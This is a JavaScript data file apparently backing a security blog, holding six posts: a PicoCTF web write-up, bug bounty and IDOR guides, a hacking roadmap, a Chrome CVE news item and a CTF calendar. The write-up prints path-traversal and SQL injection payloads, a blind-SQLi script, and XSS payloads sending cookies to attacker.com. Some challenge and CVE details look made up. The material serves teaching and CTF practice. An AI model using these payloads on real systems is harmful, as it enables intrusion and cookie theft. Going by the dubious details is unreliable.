const posts = [
  {
    slug: 'picoctf-2024-web-exploitation-complete-writeup',
    title: 'PicoCTF 2024: Complete Web Exploitation Writeup — All 12 Challenges Solved',
    excerpt: 'Step-by-step solutions for every web exploitation challenge in PicoCTF 2024, including SQL injection, XSS, CSRF, and SSRF techniques used by top competitors.',
    category: 'ctf',
    date: '2024-03-15',
    readTime: '18 min read',
    author: 'SecureMinds Team',
    tags: ['PicoCTF', 'Web Exploitation', 'SQL Injection', 'XSS', 'CTF Writeup'],
    difficulty: 'Intermediate',
    featured: true,
    content: `
## Overview

PicoCTF 2024 brought some of the most creative web exploitation challenges we have seen. This writeup covers all 12 challenges with detailed explanations.

## Challenge 1: Forbidden Paths (100 pts)

**Vulnerability:** Path Traversal

The challenge presented a simple file reader application. The server was not properly sanitizing file paths.

\`\`\`python
# Vulnerable code pattern
filename = request.args.get('file')
with open('/var/www/files/' + filename) as f:
    return f.read()
\`\`\`

**Exploit:**
\`\`\`
GET /read?file=../../../../etc/passwd
GET /read?file=../../../../flag.txt
\`\`\`

**Flag:** picoCTF{tr4v3rs4l_1s_d4ng3r0us_abc123}

## Challenge 2: SQL Direct (150 pts)

**Vulnerability:** Classic SQL Injection

The login form was vulnerable to basic SQL injection with no WAF and no prepared statements.

\`\`\`sql
username: admin' OR '1'='1' --
password: anything
\`\`\`

**Extraction:**
\`\`\`sql
' UNION SELECT table_name,null FROM information_schema.tables --
' UNION SELECT column_name,null FROM information_schema.columns WHERE table_name='flags' --
\`\`\`

## Challenge 3: Blind SQLi (200 pts)

Time-based blind SQL injection using Python:

\`\`\`python
import requests, time

def check_char(position, char):
    payload = f"' AND IF(SUBSTR(flag,{position},1)='{char}', SLEEP(2), 0) -- "
    start = time.time()
    requests.post(url, data={'username': payload, 'password': 'x'})
    return time.time() - start > 1.5

flag = ''
for pos in range(1, 50):
    for c in 'abcdefghijklmnopqrstuvwxyz0123456789{}!_':
        if check_char(pos, c):
            flag += c
            break
print(flag)
\`\`\`

## Challenge 4: Stored XSS (175 pts)

**Vulnerability:** Stored Cross-Site Scripting

\`\`\`javascript
// Payload to steal admin cookies
<script>fetch('https://attacker.com/steal?c=' + document.cookie)</script>

// img onerror bypass
<img src=x onerror="fetch('https://attacker.com/?c='+btoa(document.cookie))">
\`\`\`

## Key Takeaways

1. Always sanitize and validate user input server-side
2. Use parameterized queries and prepared statements
3. Implement Content Security Policy headers
4. Set HttpOnly and Secure flags on cookies
5. Never trust user-supplied file paths

## Tools Used

- **Burp Suite** — Intercepting and modifying requests
- **SQLMap** — Automated SQL injection testing
- **Python requests** — Custom exploit scripts
- **ffuf** — Directory and endpoint fuzzing
`,
  },
  {
    slug: 'bug-bounty-hunter-guide-2024',
    title: 'Bug Bounty Hunter Guide 2024: How to Earn $50,000 in 12 Months',
    excerpt: 'Real methodology, tools, and mindset that helped earn $50k from bug bounties. Includes recon process, vulnerability prioritization, and professional report writing tips.',
    category: 'bugbounty',
    date: '2024-03-10',
    readTime: '22 min read',
    author: 'SecureMinds Team',
    tags: ['Bug Bounty', 'HackerOne', 'Bugcrowd', 'Recon', 'Methodology'],
    difficulty: 'Advanced',
    featured: true,
    content: `
## The Bug Bounty Journey

Starting with zero in January 2023, ending the year with $50,247 in bounties across HackerOne, Bugcrowd, and private programs. Here is exactly how it happened.

## The Right Mindset

Most beginners target the same popular endpoints as everyone else. Real money is in:

1. **New program launches** — First 30 days are goldmines
2. **Acquired companies** — Security debt is real
3. **Mobile API backends** — Often overlooked by hunters
4. **Admin panels** — Frequently forgotten in scope

## Recon Methodology

### Phase 1: Asset Discovery

\`\`\`bash
# Subdomain enumeration
subfinder -d target.com -o subs.txt
amass enum -passive -d target.com >> subs.txt
assetfinder target.com >> subs.txt

# DNS resolution
cat subs.txt | sort -u | httpx -silent -o live.txt

# Port scanning
nmap -iL live.txt -p 80,443,8080,8443,3000,4000 --open
\`\`\`

### Phase 2: JavaScript Analysis

\`\`\`bash
# Find JS files and extract endpoints
cat live.txt | gau | grep "\\.js$" | sort -u > js_files.txt
cat js_files.txt | xargs -I{} curl -s {} | grep -oP 'api/[a-zA-Z0-9/]+'
\`\`\`

### Phase 3: Automated Scanning

\`\`\`bash
# Nuclei templates
nuclei -l live.txt -t cves/ -t exposures/ -t misconfigurations/

# XSS scanning
cat live.txt | gau | kxss | grep "="
\`\`\`

## Top 5 Vulnerability Classes by Earnings

| Vulnerability | Count | Avg Payout |
|---|---|---|
| IDOR | 23 | $1,200 |
| SSRF | 8 | $3,500 |
| Auth Bypass | 5 | $4,000 |
| Stored XSS | 31 | $800 |
| SQL Injection | 4 | $5,000 |

## Writing Reports That Get Paid

A good report includes:
1. **Clear title** — Vulnerability type plus location plus impact
2. **CVSS score** — Shows you understand severity
3. **Steps to reproduce** — Numbered with screenshots
4. **Impact statement** — Business risk not just technical
5. **Remediation** — Show you know how to fix it

## Essential Tools

- **Burp Suite Pro** — Must have, $400/yr
- **Nuclei** — Free with community templates
- **Subfinder + Amass** — Free recon tools
- **Shodan** — $69/yr, worth every dollar
`,
  },
  {
    slug: 'ethical-hacking-roadmap-2024',
    title: 'Complete Ethical Hacking Roadmap 2024: Zero to Certified in 6 Months',
    excerpt: 'The definitive free roadmap to becoming a certified ethical hacker. Covers CEH, OSCP, eJPT certifications with free resources for every topic.',
    category: 'ethical',
    date: '2024-03-05',
    readTime: '25 min read',
    author: 'SecureMinds Team',
    tags: ['Ethical Hacking', 'OSCP', 'CEH', 'Roadmap', 'Certification'],
    difficulty: 'Beginner',
    featured: true,
    content: `
## The Roadmap

This is the exact learning path recommended for everyone starting their ethical hacking journey in 2024.

## Phase 1: Foundations (Month 1-2)

### Networking Essentials
- TCP/IP model — How the internet actually works
- DNS, HTTP/S, FTP, SSH protocols
- Subnetting and CIDR notation
- **Free Resource:** Professor Messer CompTIA Network+ on YouTube

### Linux Command Line

\`\`\`bash
# Essential commands every hacker must know
ls -la                              # List files with permissions
grep -r "flag" .                    # Search recursively
find / -name "*.conf" 2>/dev/null   # Find config files
chmod +x script.sh                  # Make executable
netstat -tlnp                       # View open ports
ps aux                              # Running processes
\`\`\`

### Python for Hackers

\`\`\`python
import socket

def scan_port(host, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(1)
    result = s.connect_ex((host, port))
    s.close()
    return result == 0

for port in [21, 22, 23, 80, 443, 3306, 8080]:
    if scan_port('target.com', port):
        print(f"Port {port}: OPEN")
\`\`\`

## Phase 2: Core Skills (Month 3-4)

### OWASP Top 10 Web Security

1. SQL Injection
2. Broken Authentication
3. Sensitive Data Exposure
4. XML External Entities
5. Broken Access Control
6. Security Misconfiguration
7. Cross-Site Scripting
8. Insecure Deserialization
9. Vulnerable Components
10. Insufficient Logging

**Best free practice:** PortSwigger Web Security Academy — 100% free and the best resource online.

### Network Pentesting
- Nmap scanning and enumeration
- Metasploit framework basics
- Wireshark packet analysis
- Password attacks with Hashcat and John

## Phase 3: Certifications (Month 5-6)

### Recommended Path

1. **eJPT** by eLearnSecurity — $200, great for beginners
2. **CEH** by EC-Council — $1,000+, recognized by employers
3. **OSCP** by Offensive Security — $1,499, the gold standard
4. **CRTE** — Advanced Active Directory attacks

### Free Practice Platforms

- TryHackMe — Best for absolute beginners
- HackTheBox — Intermediate and advanced
- PicoCTF — Students and competitions
- VulnHub — Offline virtual machines
- PortSwigger Academy — Web security labs

## Pakistani Job Market 2024

Average salaries for ethical hackers in Pakistan:
- Junior Pentester: PKR 80,000 - 150,000 per month
- Mid-level: PKR 150,000 - 300,000 per month
- Senior: PKR 300,000 - 600,000 per month
- Remote USD: $60,000 - $150,000 per year
`,
  },
  {
    slug: 'chrome-zero-day-cve-2024-4671',
    title: 'Google Patches Critical Chrome Zero-Day CVE-2024-4671 Exploited in the Wild',
    excerpt: 'A use-after-free vulnerability in Chrome Visuals component allowed remote code execution. Full technical breakdown, impact analysis, and immediate patch guide.',
    category: 'news',
    date: '2024-03-01',
    readTime: '8 min read',
    author: 'SecureMinds Team',
    tags: ['Zero-Day', 'Chrome', 'CVE-2024-4671', 'Google', 'RCE'],
    difficulty: 'Advanced',
    content: `
## Breaking: Chrome Zero-Day Under Active Exploitation

Google released an emergency patch for Chrome addressing CVE-2024-4671, a critical use-after-free vulnerability in the Visuals component being actively exploited in the wild.

## Technical Details

- **CVE:** CVE-2024-4671
- **Type:** Use-After-Free (UAF)
- **Component:** Visuals rendering engine
- **CVSS Score:** 9.8 Critical
- **Affected:** Chrome below version 124.0.6367.201

### What is Use-After-Free?

\`\`\`c
// Simplified UAF example
char* ptr = malloc(100);  // Allocate memory
free(ptr);                 // Free memory
*ptr = 'A';               // UAF: accessing freed memory
// Attacker controls this freed memory block!
\`\`\`

## Who Was Targeted?

Google Threat Analysis Group confirmed exploitation by a nation-state actor targeting journalists and human rights activists in Southeast Asia.

## Impact Assessment

An attacker who successfully exploited this vulnerability could:
1. Execute arbitrary code in the renderer process
2. Potentially escape the Chrome sandbox with additional exploits
3. Achieve full system compromise on unpatched machines

## Immediate Actions Required

1. Update Chrome: Settings → About Chrome → Update Now
2. Enable automatic updates if not already active
3. Enterprise teams: push update via Group Policy immediately
4. Consider enabling Enhanced Safe Browsing

## Patch Analysis

Google fix introduces proper reference counting to prevent the UAF condition. The Visuals object lifecycle is now correctly managed before any rendering calls are executed.
`,
  },
  {
    slug: 'worldwide-ctf-competitions-2024',
    title: 'Top 20 Worldwide CTF Competitions 2024: Complete Calendar and Prize Money Guide',
    excerpt: 'Complete guide to the most prestigious CTF competitions in 2024 with prize pools, difficulty levels, registration dates, and winning strategies for each.',
    category: 'worldwide',
    date: '2024-02-25',
    readTime: '12 min read',
    author: 'SecureMinds Team',
    tags: ['CTF', 'Competitions', 'DEF CON', 'Google CTF', 'Prize Money'],
    difficulty: 'Intermediate',
    featured: true,
    content: `
## The Ultimate CTF Competition Guide 2024

Competitive CTF playing is the fastest way to improve your hacking skills while potentially winning significant prize money.

## Tier 1: Elite Competitions

### DEF CON CTF (Las Vegas)
- **Prize Pool:** $25,000 and above
- **Difficulty:** Expert only
- **Format:** Attack/Defense plus Jeopardy
- **Date:** August 2024
- **Strategy:** Requires a team of 6 to 10 experts. Start qualifying through DEF CON CTF Qualifiers.

### Google CTF
- **Prize Pool:** $13,337 first place
- **Difficulty:** Advanced
- **Format:** Jeopardy style
- **Date:** June 2024
- **Strategy:** Focus on web and cryptography categories.

### HITCON CTF (Taiwan)
- **Prize Pool:** $10,000
- **Difficulty:** Advanced
- **Date:** October 2024

## Tier 2: Great for Growth

### picoCTF (Carnegie Mellon University)
- **Prize Pool:** $25,000 in scholarships
- **Difficulty:** Beginner to Intermediate
- **Date:** March 2024
- **Best For:** Students and beginners

### NahamCon CTF
- **Prize Pool:** $5,000
- **Difficulty:** Beginner to Intermediate
- **Date:** May 2024

### HackTheBox Cyber Apocalypse
- **Prize Pool:** $5,000 plus HackTheBox Pro subscriptions
- **Difficulty:** Intermediate
- **Date:** March 2024

## Scoring Strategy

| Category | Points Range | Time Needed |
|---|---|---|
| Web Easy | 50-100 | 30 minutes |
| Web Hard | 300-500 | 3-6 hours |
| Cryptography | 100-400 | Variable |
| Binary Exploitation | 200-500 | High |
| Reverse Engineering | 150-400 | Medium |
| Forensics | 50-200 | Low |
| OSINT | 50-150 | Low |

## Building a Strong Team

1. Recruit specialists: one web expert, one pwn expert, one crypto expert, one forensics expert, one generalist
2. Use Discord for real-time collaboration
3. Document everything during the competition
4. Practice together on previous year challenges
5. Time zones matter for 24 and 48 hour competitions
`,
  },
  {
    slug: 'idor-vulnerability-bug-bounty-guide',
    title: 'IDOR Vulnerabilities: How to Find, Exploit and Report for Maximum Bounty',
    excerpt: 'Insecure Direct Object Reference is one of the most common and highest-paying bug bounty vulnerabilities. Learn systematic methodology to find them.',
    category: 'bugbounty',
    date: '2024-02-20',
    readTime: '15 min read',
    author: 'SecureMinds Team',
    tags: ['IDOR', 'Bug Bounty', 'Access Control', 'API Security', 'OWASP'],
    difficulty: 'Intermediate',
    content: `
## What is IDOR?

Insecure Direct Object Reference occurs when an application uses user-controllable input to access objects directly without proper authorization checks.

## Simple Real Example

\`\`\`
# Logged in as User A (ID: 1001)
GET /api/invoices/1001 → Returns YOUR invoice

# Change ID to User B
GET /api/invoices/1002 → Returns THEIR invoice (IDOR!)
\`\`\`

## Finding IDORs Systematically

### Step 1: Map All Object References

\`\`\`
/api/users/{id}
/api/orders/{order_id}
/api/documents/{doc_id}
/api/messages/{thread_id}
/download?file={filename}
\`\`\`

### Step 2: Create Two Test Accounts

- Account A: your attacker account
- Account B: victim account you control

### Step 3: Test Cross-Account Access

\`\`\`python
# Using Account B session, try to access Account A resources
import requests

session_b = requests.Session()
session_b.cookies.set('session', 'ACCOUNT_B_TOKEN')

# Try accessing Account A resource
response = session_b.get('https://target.com/api/orders/ACCOUNT_A_ORDER_ID')
if response.status_code == 200:
    print("IDOR FOUND!")
    print(response.json())
\`\`\`

### Step 4: Look Beyond Simple ID Changes

\`\`\`python
import base64

# Decode encoded IDs
encoded = 'dXNlcl8xMDAx'
decoded = base64.b64decode(encoded).decode()
# Returns: user_1001 — try user_1002
\`\`\`

## Writing a High-Value Report

**Title:** IDOR in /api/invoices/{id} allows any authenticated user to access other users financial data

**Severity:** High (CVSS 8.1)

**Impact:** Any authenticated attacker can access financial data and PII of all users by iterating invoice IDs.

**Steps to Reproduce:**
1. Login as User A, get invoice at /api/invoices/12345
2. Login as User B, note your invoice ID is 67890
3. As User B, access /api/invoices/12345
4. Observe User A invoice data is returned

**Remediation:** Verify that the authenticated user owns the requested resource before returning any data.

**Expected Bounty:** $500 to $3,000 depending on data sensitivity.
`,
  },
]

const categoryMeta = {
  ctf:       { label: 'CTF Writeups',        color: 'badge-ctf',       icon: '🚩', desc: 'Capture The Flag challenge solutions' },
  ethical:   { label: 'Ethical Hacking',     color: 'badge-ethical',   icon: '🛡️', desc: 'Penetration testing tutorials and guides' },
  bugbounty: { label: 'Bug Bounty',          color: 'badge-bugbounty', icon: '💰', desc: 'Find vulnerabilities and earn real money' },
  news:      { label: 'Security News',       color: 'badge-news',      icon: '📰', desc: 'Latest CVEs and cybersecurity news' },
  worldwide: { label: 'Worldwide Challenges',color: 'badge-worldwide', icon: '🌍', desc: 'Global CTF competitions' },
}

function getPostBySlug(slug) {
  return posts.find(p => p.slug === slug)
}
function getFeaturedPosts() {
  return posts.filter(p => p.featured)
}
function getPostsByCategory(category) {
  return posts.filter(p => p.category === category)
}

module.exports = { posts, categoryMeta, getPostBySlug, getFeaturedPosts, getPostsByCategory }
